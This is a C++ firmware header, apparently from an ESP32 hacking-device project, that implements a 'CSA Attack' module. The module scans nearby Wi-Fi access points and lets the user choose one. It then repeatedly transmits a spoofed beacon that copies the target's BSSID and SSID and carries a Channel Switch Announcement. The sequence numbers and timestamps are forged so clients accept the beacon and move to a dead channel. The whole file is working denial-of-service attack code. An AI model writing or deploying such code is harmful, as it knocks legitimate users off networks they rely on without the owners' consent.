#pragma once
// CSA Attack: spoofed beacon carrying a Channel Switch Announcement IE that
// tells a target AP's clients to jump to a dead channel (a denial of service).
// Ported byte-exact from V1 src/wifi_csa.h (build_csa_beacon / csa_stamp).
// Device-agnostic: abstract Display + Nav + RadioArbiter only.
#include <Arduino.h>
#include <cstdio>
#include <cstring>
#include <WiFi.h>
#include <esp_wifi.h>
#include "../../core/module.h"
#include "../../core/radio.h"
#include "../../core/theme.h"
#include "../../core/layout.h"     // responsive layout helpers (lay::)
#include "../../core/wifi_raw.h"   // raw 802.11 TX enabler (shared)
#include "../../core/wifi_bands.h" // dual-band support (ensureDualBand, no-op off EVIL_DUALBAND)

namespace evil {

class CsaAttackModule : public Module {
 public:
  const char* name() const override { return "CSA Attack"; }
  uint32_t    caps() const override { return CAP_WIFI; }
  uint16_t    heapBudgetK() const override { return 20; }

  bool enter(Context& ctx) override {
    radio().acquire(Radio::WIFI);
    bands::ensureDualBand();   // dual-band scan so 5GHz targets appear (no-op elsewhere)
    state_ = SCANNING;
    n_ = 0; sel_ = 0; top_ = 0; sent_ = 0;
    WiFi.scanDelete();
    WiFi.scanNetworks(true /*async*/, true /*show_hidden, V1 parity*/);
    Serial.println("[csa] scanning");
    draw(ctx);
    return true;
  }

  Tick loop(Context& ctx) override {
    switch (state_) {
      case SCANNING: {
        int r = WiFi.scanComplete();
        // V1 treats any non-positive result as "No AP found"; -1 means still
        // running, so only act once the async scan has settled.
        if (r != WIFI_SCAN_RUNNING) {
          n_ = (r > 0) ? r : 0;
          state_ = (n_ > 0) ? PICKING : NOAP;
          draw(ctx);
        }
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        break;
      }
      case NOAP: {
        // V1 'No AP found' screen: dismissed by either ENTER or BACK, both of
        // which exit the feature back to the main menu.
        if (ctx.nav == Nav::BACK || ctx.nav == Nav::SELECT) return Tick::DONE;
        break;
      }
      case PICKING: {
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        if (ctx.nav == Nav::UP   && sel_ > 0)      { sel_--; draw(ctx); }
        else if (ctx.nav == Nav::DOWN && sel_ < n_ - 1) { sel_++; draw(ctx); }
        else if (ctx.nav == Nav::SELECT && n_ > 0) startAttack(ctx);
        break;
      }
      case ATTACKING: {
        // V1: BACK breaks the loop so menu() returns and the user lands back on
        // the MAIN menu (the feature exits).
        if (ctx.nav == Nav::BACK) return Tick::DONE;
        // V1: ENTER toggles the attack running/stopped in place.
        if (ctx.nav == Nav::SELECT) { running_ = !running_; draw(ctx); }
        if (running_) {
          for (int k = 0; k < 8; ++k) {
            csaStamp(frame_);
            esp_wifi_80211_tx(WIFI_IF_STA, frame_, flen_, false);
            ++sent_;
          }
          if (millis() - lastDraw_ > 300) { lastDraw_ = millis(); draw(ctx); }
          delay(5);
        } else {
          delay(15);
        }
        break;
      }
    }
    return Tick::CONTINUE;
  }

  void exit(Context& ctx) override {
    (void)ctx;
    WiFi.scanDelete();
    Serial.printf("[csa] stop, sent %lu frames\n", (unsigned long)sent_);
    radio().release();
  }

 private:
  enum State { SCANNING, PICKING, NOAP, ATTACKING };

  void startAttack(Context& ctx) {
    uint8_t bssid[6];
    const uint8_t* b = WiFi.BSSID(sel_); if (b) memcpy(bssid, b, 6); else memset(bssid, 0, 6);
    String ssid = WiFi.SSID(sel_);
    realCh_ = (uint8_t)WiFi.channel(sel_);
    // Announce a switch to a channel far from the real one (clients follow and
    // lose the AP, which stays put). V1: +/-5 offset, no clamp.
    newCh_ = (realCh_ <= 6) ? (uint8_t)(realCh_ + 5) : (uint8_t)(realCh_ - 5);
    flen_ = buildCsaBeacon(frame_, bssid, ssid.c_str(), realCh_, newCh_);
    // V1 forces STA mode and drops any association before pinning the channel.
    WiFi.mode(WIFI_STA); WiFi.disconnect();
    bands::ensureDualBand();   // re-arm dual band after WiFi.mode so a 5GHz realCh_ is accepted (no-op elsewhere)
    esp_wifi_set_channel(realCh_, WIFI_SECOND_CHAN_NONE);
    sent_ = 0; lastDraw_ = 0;
    // V1 enters the attack screen STOPPED; it transmits only after the user
    // presses ENTER.
    running_ = false;
    state_ = ATTACKING;
    Serial.printf("[csa] start ssid=%s realch=%u newch=%u\n", ssid.c_str(), realCh_, newCh_);
    draw(ctx);
  }

  // Byte-exact from V1 build_csa_beacon.
  static int buildCsaBeacon(uint8_t* buf, const uint8_t* bssid, const char* ssid,
                            uint8_t realch, uint8_t newch) {
    int n = 0;
    buf[n++] = 0x80; buf[n++] = 0x00;
    buf[n++] = 0x00; buf[n++] = 0x00;
    for (int i = 0; i < 6; i++) buf[n++] = 0xFF;
    memcpy(buf + n, bssid, 6); n += 6;
    memcpy(buf + n, bssid, 6); n += 6;
    buf[n++] = 0x00; buf[n++] = 0x00;
    for (int i = 0; i < 8; i++) buf[n++] = 0x00;
    buf[n++] = 0x64; buf[n++] = 0x00;
    buf[n++] = 0x01; buf[n++] = 0x04;
    uint8_t sl = (uint8_t)strlen(ssid); if (sl > 32) sl = 32;
    buf[n++] = 0x00; buf[n++] = sl; memcpy(buf + n, ssid, sl); n += sl;
    buf[n++] = 0x01; buf[n++] = 0x08;
    buf[n++] = 0x82; buf[n++] = 0x84; buf[n++] = 0x8b; buf[n++] = 0x96;
    buf[n++] = 0x24; buf[n++] = 0x30; buf[n++] = 0x48; buf[n++] = 0x6c;
    buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = realch;
    buf[n++] = 0x25; buf[n++] = 0x03; buf[n++] = 0x01; buf[n++] = newch; buf[n++] = 0x01;
    return n;
  }

  // Byte-exact from V1 csa_stamp: bump seq + advance TSF so our beacon looks
  // newer than the real AP's and the CSA is honoured.
  static void csaStamp(uint8_t* buf) {
    static uint16_t seq = 0;
    static uint64_t tsf = 0x0000010000000000ULL;
    uint16_t sc = (uint16_t)((seq++ & 0x0FFF) << 4);
    buf[22] = sc & 0xFF; buf[23] = (sc >> 8) & 0xFF;
    tsf += 0x19000;
    for (int i = 0; i < 8; i++) buf[24 + i] = (uint8_t)(tsf >> (8 * i));
  }

  void draw(Context& ctx) {
    Display& d = ctx.display;
    const int W = d.width();
    d.setText(theme().menuTextUnfoc, theme().menuBg, lay::title(d));   // V1 wifi_csa uses 1.5 for headers/content; size set before layout math
    const int hb = d.fontHeight() + lay::px(d, 8);
    d.clear(theme().menuBg);

    if (state_ == SCANNING) {
      // V1: plain black screen, yellow 'Scanning APs...' at (6,40), no top bar.
      d.setText(color::Yellow, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 40), "Scanning APs...");
      d.flush();
      return;
    }
    if (state_ == NOAP) {
      // V1: 'No AP found' orange at (6,40), waits for ENTER or BACK.
      d.setText(color::Orange, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 40), "No AP found");
      d.flush();
      return;
    }
    if (state_ == ATTACKING) {
      // V1 draw(): dark-gray top bar + green divider, fixed coordinates.
      const Color barBg = (Color)0x0841;
      const Color csaBlue = (Color)0x5AEB;
      d.fillRect(0, 0, W, lay::px(d, 14), barBg);
      d.drawFastHLine(0, lay::px(d, 14), W, color::Green);
      d.setText(color::Green, barBg, lay::title(d));
      d.text(lay::px(d, 6), 0, "CSA Attack");
      char l[48];
      snprintf(l, sizeof(l), "%.18s", WiFi.SSID(sel_).c_str());
      d.setText(color::White, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 24), l);
      snprintf(l, sizeof(l), "ch %d -> %d", (int)realCh_, (int)newCh_);
      d.setText(csaBlue, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 48), l);
      d.setText(running_ ? color::Red : theme().menuTextUnfoc, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 72), running_ ? "[ ATTACKING ]" : "[ stopped ]");
      snprintf(l, sizeof(l), "beacons: %lu", (unsigned long)sent_);
      d.setText(color::Green, color::Black, lay::title(d));
      d.text(lay::px(d, 6), lay::px(d, 92), l);
      d.setText(theme().menuTextUnfoc, color::Black, lay::body(d));
      d.text(lay::px(d, 6), d.height() - lay::px(d, 13), "ENTER start/stop  BACK exit");
      d.flush();
      return;
    }
    // PICKING
    d.fillRect(0, 0, W, hb, theme().taskbarBg);
    d.setText(theme().taskbarText, theme().taskbarBg, lay::title(d));
    d.text(lay::px(d, 6), lay::px(d, 4), "CSA: pick AP");   // V1 header wording + x=6
    int rh = d.fontHeight() + lay::px(d, 4);
    int y = hb + lay::px(d, 2);
    int rows = (d.height() - hb) / rh;
    if (sel_ < top_) top_ = sel_;
    if (sel_ >= top_ + rows) top_ = sel_ - rows + 1;
    for (int i = 0; i < rows; ++i) {
      int idx = top_ + i;
      if (idx >= n_) break;
      bool cur = (idx == sel_);
      if (cur) d.fillRect(0, y, W, rh, theme().menuSelBg);
      d.setText(cur ? theme().menuTextFocus : theme().menuTextUnfoc, cur ? theme().menuSelBg : theme().menuBg, lay::title(d));
      char line[48];
      snprintf(line, sizeof(line), "%.16s c%d", WiFi.SSID(idx).c_str(), WiFi.channel(idx));
      d.text(lay::px(d, 6), y + lay::px(d, 1), line);   // V1 row x=6
      y += rh;
    }
    d.flush();
  }

  State    state_ = SCANNING;
  int      n_ = 0, sel_ = 0, top_ = 0;
  uint8_t  frame_[128];
  int      flen_ = 0;
  uint8_t  realCh_ = 1, newCh_ = 1;
  bool     running_ = false;
  uint32_t sent_ = 0, lastDraw_ = 0;
};

}  // namespace evil
